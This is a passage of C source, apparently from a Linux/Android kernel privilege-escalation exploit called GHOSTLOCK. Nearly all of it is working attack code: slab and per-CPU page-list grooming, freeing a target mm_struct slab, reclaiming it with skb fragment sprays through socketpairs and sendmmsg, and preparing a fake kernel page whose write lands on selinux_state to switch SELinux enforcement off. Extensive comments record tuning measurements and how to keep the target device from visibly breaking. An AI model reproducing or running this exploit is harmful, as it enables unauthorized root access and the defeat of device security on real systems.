  for (int p = 0; p < reclaim_pairs; p++) {
    SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv[p]));
    setsockopt(reclaim_sv[p][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    int reclaim_flags = fcntl(reclaim_sv[p][0], F_GETFL, 0);
    if (reclaim_flags >= 0) {
      fcntl(reclaim_sv[p][0], F_SETFL, reclaim_flags | O_NONBLOCK);
    }
    if (g_diag) {
      socklen_t olen = sizeof(sndbuf);
      int got = -1;
      getsockopt(reclaim_sv[p][0], SOL_SOCKET, SO_SNDBUF, &got, &olen);
      /* each queued skb is SKB_SEND_SIZE and holds one order-N frag page */
      pr_info("[spray] reclaim pair %d sndbuf=%d bytes -> up to %d frag pages\n",
              p, got, got > 0 ? (int)(got / (int)SKB_SEND_SIZE) : 0);
      log_sync();
    }
  }
  int pcp_shaping_sv[2];
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv));

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;

  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));

  pin_to_core(CORE);
  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  /* Everything above is setup; everything below is the window that must not
   * lose the target block.  Sample the machine's mood once, here, where a
   * /proc read is still harmless, and optionally wait for it to calm down. */
  churn_report_and_idle_gate();
  unsigned long mm_num0 = 0, mm_slabs0 = 0, mm_act0 = 0;
  int mm_probe0 = mm_slab_probe(&mm_num0, &mm_slabs0, &mm_act0);
  diag_snap("F0 before frees");
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    SYSCHK(close(pre_ctx.memfds[i]));
    pre_ctx.memfds[i] = -1;
  }
  diag_snap("F1 pre freed");
  /* One object of the window is deliberately left allocated: it keeps the
   * tail slab of the run off the buddy, so the target slab cannot coalesce
   * with it into a higher order and stop being popped by an order-N frag. */
  for (size_t i = 0; i < post_ctx.mm_cnt - 1; i++) {
    SYSCHK(close(post_ctx.memfds[i]));
    post_ctx.memfds[i] = -1;
  }
  diag_snap("F2 post freed");
  for (size_t i = 0; i < spray_ctx.mm_cnt; i += mm_objs_per_slab) {
    SYSCHK(close(spray_ctx.memfds[i]));
    spray_ctx.memfds[i] = -1;
  }
  diag_snap("F3 spray freed");

  /* GHOSTLOCK_FLUSH bitmask:
   *   bit 0 (1) = burst *before* close(memfd_leak).  Its job is to move the
   *               target slab (partial, frozen) onto the node partial list, so
   *               that the very next object free takes __slab_free()'s
   *               `slab_empty` path and discards the 4 pages immediately.
   *   bit 1 (2) = burst *after* it.  That one forces __unfreeze_partials() one
   *               more time, which is the only thing that can recycle a target
   *               slab that was already frozen-and-empty at the last free
   *               (__slab_free() returns early for those).
   * Both default on: they consume disjoint slabs, so neither starves the other.
   * The blocks they release below the target cannot shadow it, and the ones
   * released by bit 1 that land on top are counted by GHOSTLOCK_SENDS.
   *
   * SEE D2/D3 IN THE PORT DEVIATION LEDGER (top of this file).  Measured
   * 2026-10-01: bit0 is load-bearing (FLUSH=0 panics at BFU, reproducibly, with
   * both gl122 and gl123); bit1 has never fired at all -- every run prints
   * post=0 -- so FLUSH=1 and FLUSH=3 behave identically here. */
  int do_flush = 3;
  {
    const char *s = getenv("GHOSTLOCK_FLUSH");
    if (s && *s) {
      do_flush = atoi(s);
    }
  }

  int poked_pre = 0;
  int poked_post = 0;

  if (do_flush & 1) {
    poked_pre = flush_pcp_burst("pre-close", &t_spray, 0);
    diag_snap("F5b pre-flush");
  }

  SYSCHK(close(pcp_shaping_sv[0]));
  SYSCHK(close(pcp_shaping_sv[1]));
  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  if (g_diag >= 2) {
    diag_snap("F5 before leak close");
  }
  /* Isolated witness for the target slab itself.  Everything that could
   * discard an mm_struct slab on its own has already run by this point (the
   * pre/post/spray closes and the pre-close burst), so the delta between here
   * and the end of the reclaim is the target slab -- plus, when
   * GHOSTLOCK_FLUSH has bit 1 set, the handful of slabs the post-close burst
   * pokes loose.  Run the diagnostic sweep with GHOSTLOCK_FLUSH=0 or 1 to
   * read it unambiguously. */
  /* DIAGNOSTIC ONLY -- this read must stay out of the critical span.
   *
   * Upstream's prepare() has exactly two frees in this region and nothing
   * between them:
   *     close(pcp_shaping_sv[0]); close(pcp_shaping_sv[1]);   // shaping free
   *     sched_yield() x4
   *     close(leak_fd);                                      // target free
   * so the target's 4 pages land on the PCP LIFO head and upstream's reclaim --
   * one socketpair, SKB_RECLAIM_SENDS = 4 -- pops them immediately.
   *
   * This port used to run mm_slab_probe() unconditionally right here.  That is
   * a /proc/slabinfo read: seq_read allocates a buffer, slab_seq_show() walks
   * every cache, and the syscall's own allocations are served from the very
   * per-CPU list whose ordering the shaping free just established.  Whatever
   * it leaves behind, the target free is no longer guaranteed to be the head.
   * Measured 2026-10-01 at AFU: geometry perfect (target slab discarded,
   * reclaim 1248 frag pages, prepare ok attempt=1) and the first walk still
   * dereferenced a stale mm_struct -- i.e. the payload page was never ours.
   * GHOSTLOCK_DIAG=2 brings the witness back for offline work. */
  unsigned long mm_num5 = 0, mm_slabs5 = 0, mm_act5 = 0;
  int mm_probe5 = 0;
  if (g_diag >= 2) {
    mm_probe5 = mm_slab_probe(&mm_num5, &mm_slabs5, &mm_act5);
  }
  /* One burst, immediately before the target free.  Releasing ~1000 order-2
   * blocks at once drives pcp->count past `high`, so the very next
   * free_unref_page_commit() -- the one for the target slab -- goes through
   * free_pcppages_bulk() to the buddy instead of parking 4 pages on a per-CPU
   * list that the reclaim does not address. */
  /* GHOSTLOCK_PRESTEAL_HOLD=1 keeps the order-2 pool *held* through the whole
   * window and releases it only after the reclaim.
   *
   * The default releases the ~1040 blocks one instruction before the target
   * free.  That is what pushes pcp->count past `high` so the target free is
   * committed to the buddy (the author's fix for "the payload page never
   * appeared at base"), but it also means 1040 free blocks sit between the
   * reclaim and its target -- fine on a quiet machine, where the target is the
   * head, and useless when it is not.  Held instead, the pool keeps draining
   * the UNMOVABLE order-2 list for the *whole* run, so the mm_struct spray has
   * to come through __rmqueue_fallback() and the target slab's pageblock gets
   * relabelled UNMOVABLE, which is what makes the freed 4 pages land on a
   * pindex an UNMOVABLE skb frag can actually pop.  Opt-in, so the BFU-proven
   * default is untouched. */
  int presteal_hold_through = 0;
  {
    const char *h = getenv("GHOSTLOCK_PRESTEAL_HOLD");
    if (h && *h && strcmp(h, "0") != 0) presteal_hold_through = 1;
  }
  int presteal_released = 0;
  if (use_presteal == 1 && !presteal_hold_through) {
    presteal_released = presteal_pool(0, &pk_iov);
  }
  SYSCHK(close(memfd_leak));
  memfd_leak = -1;
  /* MOVABLE side channel, first thing after the target free: the block has just
   * been committed (D1's release pushed pcp->count past `high`, so it went to
   * the buddy) and page-cache reads are the only allocation type that can
   * split and pick up an order-2 block whose pageblock is still MIGRATE_MOVABLE
   * -- which is the AFU failure mode.  Anything the UNMOVABLE frag sweep below
   * cannot reach on a MOVABLE list, this can.  Order matters: run it BEFORE the
   * frag sends so the free is still "fresh" for the splitting reads. */
  int mov_alloced = mov_stream_run();

  if (do_flush & 2) {
    /* Seeds the per-CPU partial list with fresh full->partial transitions from
     * slabs the pre-close burst did not touch, so the drain really fires *now*,
     * while the target is empty.  This is the only path that can recycle a
     * target slab that __slab_free() left frozen-and-empty.  The empties it
     * recycles land on top of the target in the LIFO PCP list, so
     * GHOSTLOCK_SENDS must exceed their count; 4 pairs x ~26 skbs covers a
     * handful of empties with room to spare. */
    poked_post = flush_pcp_burst("post-close", &t_spray, mm_objs_per_slab);
  }

  /* --- critical window --------------------------------------------------
   * From close(memfd_leak) to the winning frag allocation nothing but close()
   * and the reclaim syscall may run: no printf/fsync (page cache + f2fs
   * metadata) and no /proc reads (seq_file kvmalloc).  Every diagnostic is
   * emitted after the sends instead.
   *
   * The reclaim itself is therefore batched into as few syscalls as
   * possible.  The target block sits at the head of its free list, so what
   * decides the race is how many other order-2 allocations slip in between
   * the free and our first frag allocation -- not how many fragments we
   * queue.  sendmmsg() turns the per-pair burst of 64 free()/sendmsg() pairs
   * into one syscall, which both shortens that interval by two orders of
   * magnitude and removes every userspace window (preemption, signal, IRQ
   * return path) from it.  GHOSTLOCK_SENDM=0 restores the old loop for A/B. */
  int reclaim_sends = reclaim_send_count();
  if (reclaim_sends == 0) {
    /* Probe mode: nothing follows, so a snapshot here is safe and it is the
     * only window on this device where the free's effect is not buried under
     * the reclaim's own kmalloc-4k slab growth. */
    diag_snap("F6 leak closed, no sends");
  }
  int use_sendm = 1;
  {
    const char *s = getenv("GHOSTLOCK_SENDM");
    if (s && *s && strcmp(s, "0") == 0) {
      use_sendm = 0;
    }
  }
  int reclaim_pairs_used = 0;
  int reclaim_queued = 0;
  int reclaim_attempts = 0;
  int reclaim_errno = 0;
  if (reclaim_sends > 1 && use_sendm) {
    struct mmsghdr batch[SKB_RECLAIM_SENDS];
    memset(batch, 0, sizeof(batch));
    for (int i = 0; i < reclaim_sends; i++) {
      batch[i].msg_hdr.msg_iov = &iov;
      batch[i].msg_hdr.msg_iovlen = 1;
    }
    for (int p = 0; p < reclaim_pairs; p++) {
      errno = 0;
      reclaim_attempts++;
      int n = sendmmsg(reclaim_sv[p][0], batch, (unsigned)reclaim_sends,
                       MSG_DONTWAIT);
      if (n <= 0) {
        /* this pair's queue is already full (or the call failed); every later
         * pair is still empty, so just move on instead of giving up */
        reclaim_errno = errno;
        continue;
      }
      reclaim_queued += n;
      reclaim_pairs_used++;
      if (n < reclaim_sends) {
        reclaim_errno = errno;
      }
    }
  } else {
    for (int p = 0; p < reclaim_pairs; p++) {
      int queued_here = 0;
      for (int i = 0; i < reclaim_sends; i++) {
        errno = 0;
        reclaim_attempts++;
        ssize_t sent = sendmsg(reclaim_sv[p][0], &msg, MSG_DONTWAIT);
        if (sent <= 0) {
          /* this pair's send queue is full: switch to the next pair, whose
           * queue is still empty, instead of giving up on the whole reclaim */
          reclaim_errno = errno;
          break;
        }
        queued_here++;
        reclaim_queued++;
      }
      if (queued_here > 0) {
        reclaim_pairs_used++;
      }
    }
  }

  /* The only external witness of whether the block really left the cache.
   * slabs -1 means discard_slab() ran; slabs 0 means `base` is still a live
   * mm_struct slab and no amount of fragments could have put the payload
   * there. */
  {
    unsigned long mm_num1 = 0, mm_slabs1 = 0, mm_act1 = 0;
    int mm_probe1 = mm_slab_probe(&mm_num1, &mm_slabs1, &mm_act1);
    if (mm_probe1) {
      if (mm_probe5) {
        pr_info("[slab] target window: mm %lu->%lu (%+ld) slabs %lu->%lu "
                "(%+ld) act %lu->%lu -> %s\n",
                mm_num5, mm_num1, (long)mm_num1 - (long)mm_num5, mm_slabs5,
                mm_slabs1, (long)mm_slabs1 - (long)mm_slabs5, mm_act5, mm_act1,
                (long)mm_slabs1 - (long)mm_slabs5 <= -1
                    ? "target slab discarded"
                    : "TARGET SLAB NEVER FREED");
      }
      if (mm_probe0) {
        pr_info("[slab] whole prepare: mm %lu->%lu (%+ld) slabs %lu->%lu "
                "(%+ld)\n",
                mm_num0, mm_num1, (long)mm_num1 - (long)mm_num0, mm_slabs0,
                mm_slabs1, (long)mm_slabs1 - (long)mm_slabs0);
      }
    }
  }

  diag_snap("F6+F7 leak closed + sends done");
  if (use_presteal == 1 && presteal_hold_through) {
    /* Out of the window now; releasing here only restores the machine. */
    presteal_released = presteal_pool(0, &pk_iov);
  }
  pr_info("[spray] reclaim: pairs=%d used=%d queued_frag_pages=%d attempts=%d "
          "last_errno=%d flush_poked(pre=%d post=%d) pool(held=%d seed=%d "
          "rel_pairs=%d) mov_pages=%d mov_us=%ld\n",
          reclaim_pairs, reclaim_pairs_used, reclaim_queued, reclaim_attempts,
          reclaim_errno, poked_pre, poked_post, presteal_held, presteal_seed,
          presteal_released, mov_alloced, mov_run_ns / 1000);
  pr_info("[spray] payload ready +%lldms\n", ms_since(&t_spray));
  /* Outside the critical window on purpose: this opens /proc/kpageflags, i.e.
   * a seq_file read, which must never happen between the two frees.  Gated on
   * GHOSTLOCK_DIAG so ordinary runs are untouched, and it is root-only. */
  if (g_diag >= 1) {
    verify_payload_page(base);
  }
  kernelsnitch_cleanup(ks);
  ks = NULL;

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    if (prepare_ctx.memfds[i] >= 0) {
      SYSCHK(close(prepare_ctx.memfds[i]));
      prepare_ctx.memfds[i] = -1;
    }
    kill_child(prepare_ctx.childs[i]);
  }

  return base;
}

/* True when the stage being prepared writes into selinux_state (i.e. W1).
 * Route-independent on purpose: see the long comment at the byte2 check. */
static int w1_target_is_selinux_state(void) {
  return pselect_custom_target == data_addr(SELINUX_ENFORCING);
}

uintptr_t prepare_good_kernel_page(void) {
  int max_attempts = 12;
  struct timespec t_good;
  clock_gettime(CLOCK_MONOTONIC, &t_good);
  struct timespec deadline = t_good;
  deadline.tv_sec += 240;
  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    uintptr_t base = prepare_kernel_page();
    if (base) {
      /* W1 stores this page address, so the word's byte 2 lands on
       * selinux_state.initialized.  What the kernel actually tests is BIT 0
       * of that byte, not "non-zero": every SID lookup goes through
       * selinux_initialized(), whose load of the field is compiled as a
       * bit-0 test, so an EVEN byte (0x02, 0x10, 0x4e, 0x76, 0xbc -- all of
       * them non-zero) reads back as *false*.
       *
       * MEASURED 2026-10-02, and it cost us Bluetooth a second time:
       * fire2/3/4/7/8 all wrote an even byte because this check had been
       * relaxed to "== 0" on the theory that the field is a plain bool.  The
       * kernel console then filled with
       *   SELinux: security_sid_to_context_core:  called before initial
       *   load_policy on unknown SID 1186
       * -- 180 of them, the first burst 13 s after fire8's store (T9873,
       * i.e. the thread right after fire8's own 9867..9872).  Meanwhile
       * every inode created in that window went to disk with no security
       * xattr, which is how /data/misc/bluedroid/bt_config.conf ends up
       * u:object_r:unlabeled:s0 and Bluetooth dies on "WriteToFile: unable
       * to commit file ... Permission denied".
       *
       * Worse, it also disables the cure: while initialized reads false,
       * getfilecon() fails, so the recovery's `restorecon -R` silently
       * relabels NOTHING.  The parity test is therefore not merely
       * "twice as strict as the kernel" -- it is the only correct test, and
       * relaxing it broke both the device and its repair in one stroke.
       * Cost of being strict: ~half of the prepared pages are rejected,
       * i.e. one extra prepare (~2.2 s) per rejection.  GHOSTLOCK_INIT_PARITY=0
       * restores the loose "== 0" rule for A/B only. */
      int strict_parity = 1;
      {
        const char *e = getenv("GHOSTLOCK_INIT_PARITY");
        if (e && !strcmp(e, "0")) strict_parity = 0;
      }
      unsigned byte2 = (unsigned)((fake_right >> 16) & 0xff);
      int reject = strict_parity ? ((byte2 & 1) == 0) : (byte2 == 0);
      /* WHICH STAGES DOES THIS BITE, AND WHEN DOES THE CHECK RUN?
       *
       * Only W1 stores into selinux_state: its value is base+0x100, so the
       * 64-bit store puts 0x00 over enforcing (offset 0), 0x01 over checkreqprot
       * (offset 1) and base's third byte over initialized (offset 2).
       * initialized == 0 is catastrophic and *persistent*: selinux_inode_init_security()
       * then fails, so every inode created in that window is written to disk with
       * no security xattr and is reported as u:object_r:unlabeled:s0 forever.
       * While the machine is permissive nothing complains; after the next reboot
       * (enforcing) the legitimate owner can no longer rename/unlink its own file.
       *
       * The guard used to be `pselect_custom_write == 1 && pselect_child_node` --
       * i.e. it only ran when the PSELECT route carried the stage.  W1 moved to the
       * MCAST route, the guard quietly stopped matching, and the zero byte went
       * through.  Measured 2026-10-01:
       *   /data/local/tmp files created in a rooted window: u:object_r:unlabeled:s0
       *   Bluetooth: "WriteToFile: unable to commit file from
       *   '/data/misc/bluedroid/bt_config.conf.new' to '.../bt_config.conf',
       *   error: Permission denied" -> assertion -> SIGABRT -> the manager parks
       *   the restart for 4.5 h, so Bluetooth is simply dead.
       * So key the check off the STAGE (the target), not off the route. */
      /* The guard is keyed off the STAGE (the target) ONLY.  It used to also
       * require pselect_child_node, i.e. the PSELECT arm (main.c:
       * `pselect_child_node = leaf ? 0 : 1`), so the moment W1 went out over
       * MCAST -- or over the leaf=1 arm -- the check disappeared without a
       * trace.  The stage is what decides whether this byte lands on
       * selinux_state, so key it off the stage and nothing else. */
      int stores_init_byte = w1_target_is_selinux_state();
      if (stores_init_byte && reject) {
        pr_warning("page %016zx stores byte %02x over "
                   "selinux_state.initialized (bit0=0 -> every SID lookup "
                   "fails); taking another\n",
                   (size_t)base, byte2);
      } else {
        pr_info("prepare_kernel_page ok attempt=%d +%lldms\n", attempt,
                ms_since(&t_good));
        return base;
      }
    }
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    if (now.tv_sec >= deadline.tv_sec) {
      pr_warning("prepare_kernel_page timeout after %d attempts\n", attempt);
      break;
    }
    pr_warning("prepare_kernel_page retry %d/%d +%lldms\n", attempt,
               max_attempts, ms_since(&t_good));
  }
  return 0;
}
